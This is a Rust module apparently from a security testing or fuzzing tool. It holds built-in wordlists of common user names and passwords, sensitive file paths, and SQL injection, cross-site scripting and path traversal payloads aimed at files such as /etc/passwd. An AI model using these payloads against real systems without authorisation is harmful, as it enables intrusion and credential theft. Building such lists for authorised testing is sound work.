//! Payloads that people need again and again, for a quick look. Whoever wants to be thorough loads a larger list from a file.

/// All names, in the order in which they are offered.
pub fn names() -> impl Iterator<Item = &'static str> {
    LISTS.iter().map(|(name, _)| *name)
}

pub fn items(name: &str) -> Vec<&'static str> {
    LISTS.iter().find(|(other, _)| *other == name).map(|(_, items)| items.lines().collect()).unwrap_or_default()
}

const LISTS: [(&str, &str); 12] = [
    ("Letters, a to z", "a\nb\nc\nd\ne\nf\ng\nh\ni\nj\nk\nl\nm\nn\no\np\nq\nr\ns\nt\nu\nv\nw\nx\ny\nz"),
    ("Letters, A to Z", "A\nB\nC\nD\nE\nF\nG\nH\nI\nJ\nK\nL\nM\nN\nO\nP\nQ\nR\nS\nT\nU\nV\nW\nX\nY\nZ"),
    ("Digits, 0 to 9", "0\n1\n2\n3\n4\n5\n6\n7\n8\n9"),
    ("Special characters", "'\n\"\n`\n<\n>\n&\n;\n|\n$\n(\n)\n{\n}\n[\n]\n\\\n/\n%\n#\n*\n%00\n%0a\n%0d%0a\n${7*7}\n{{7*7}}"),
    (
        "Unusual numbers",
        "0\n-1\n1\n00\n0x10\n1e3\n0.1\n127\n128\n255\n256\n32767\n32768\n65535\n65536\n2147483647\n2147483648\n-2147483648\n4294967295\n4294967296\n9223372036854775807\n9223372036854775808\nNaN\nInfinity\nnull\ntrue",
    ),
    ("HTTP methods", "GET\nHEAD\nPOST\nPUT\nPATCH\nDELETE\nOPTIONS\nTRACE\nCONNECT\nPROPFIND\nMOVE\nCOPY\nMKCOL"),
    (
        "User names",
        "admin\nadministrator\nroot\nuser\ntest\nguest\ndemo\noperator\nsupport\nsysadmin\nwebmaster\ninfo\nmanager\nstaff\nservice\nbackup\ndeveloper\ndev\nqa\nmysql\npostgres\noracle\nftp\nwww\napi\njenkins\ngit\ndeploy\nmonitor\nanonymous",
    ),
    (
        "Passwords",
        "123456\npassword\n12345678\nqwerty\n123456789\n12345\n1234\n111111\n1234567\ndragon\n123123\nbaseball\nabc123\nfootball\nmonkey\nletmein\n696969\nshadow\nmaster\n666666\nqwertyuiop\n123321\n1234567890\nsuperman\n654321\n1qaz2wsx\n7777777\n121212\n000000\nqazwsx\n123qwe\nkiller\ntrustno1\nzxcvbnm\nasdfgh\nbuster\nsoccer\nhunter\nsunshine\niloveyou\n2000\nwelcome\nwelcome1\nadmin\nadmin123\nadministrator\nroot\ntoor\npass\npassw0rd\nPassword1\nP@ssw0rd\nchangeme\ndefault\nsecret\ntest\nguest\nlogin\nprincess\nsummer",
    ),
    (
        "Files and folders",
        ".env\n.git/HEAD\n.git/config\n.svn/entries\n.htaccess\n.htpasswd\n.DS_Store\n.well-known/security.txt\nadmin\nadministrator\napi\napi/v1\napi/v2\nactuator\nactuator/env\nactuator/health\nbackup\nbackup.sql\nbackup.zip\ncgi-bin\nconfig\nconfig.json\nconfig.php\nconfig.php.bak\nconsole\ncrossdomain.xml\ndashboard\ndb.sql\ndebug\ndev\ndocs\ndump.sql\ngraphql\nhealth\nindex.php\ninfo.php\ninstall\nlogin\nlogs\nmetrics\nold\nopenapi.json\nphpinfo.php\nphpmyadmin\nprivate\nrobots.txt\nserver-status\nsetup\nsitemap.xml\nstaging\nstatus\nswagger\nswagger-ui.html\nswagger.json\ntemp\ntest\ntmp\nupload\nuploads\nweb.config\nwp-admin\nwp-config.php.bak\nwp-login.php",
    ),
    (
        "SQL injection",
        "'\n''\n\"\n`\n')\n\")\n'))\n' OR '1'='1\n' OR '1'='1'-- -\n' OR 1=1-- -\n\" OR \"1\"=\"1\n1 OR 1=1\n1 AND 1=1\n1 AND 1=2\n1' AND '1'='1\n1' AND '1'='2\n' ORDER BY 1-- -\n' ORDER BY 100-- -\n' UNION SELECT NULL-- -\n' UNION SELECT NULL,NULL-- -\n' UNION SELECT NULL,NULL,NULL-- -\n' AND SLEEP(5)-- -\n1 AND SLEEP(5)\n'; WAITFOR DELAY '0:0:5'-- -\n' || pg_sleep(5)-- -\nadmin'-- -\nadmin'#",
    ),
    (
        "Cross-site scripting",
        "<script>alert(1)</script>\n\"><script>alert(1)</script>\n'><script>alert(1)</script>\n<img src=x onerror=alert(1)>\n\"><img src=x onerror=alert(1)>\n<svg onload=alert(1)>\n\"><svg onload=alert(1)>\n<body onload=alert(1)>\n<details open ontoggle=alert(1)>\n\" autofocus onfocus=alert(1) x=\"\n' autofocus onfocus=alert(1) x='\n';alert(1)//\n\";alert(1)//\n</script><script>alert(1)</script>\njavascript:alert(1)\n${alert(1)}\n<ScRiPt>alert(1)</sCrIpT>\n<iframe srcdoc=\"<script>alert(1)</script>\">",
    ),
    (
        "Path traversal",
        "../etc/passwd\n../../etc/passwd\n../../../etc/passwd\n../../../../etc/passwd\n../../../../../etc/passwd\n../../../../../../etc/passwd\n../../../../../../../../etc/passwd\n/etc/passwd\n....//....//....//....//etc/passwd\n..%2f..%2f..%2f..%2fetc%2fpasswd\n..%252f..%252f..%252f..%252fetc%252fpasswd\n%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd\n../../../../etc/passwd%00\n..\\..\\..\\..\\windows\\win.ini\n..%5c..%5c..%5c..%5cwindows%5cwin.ini\nC:\\windows\\win.ini\nfile:///etc/passwd\n/proc/self/environ",
    ),
];
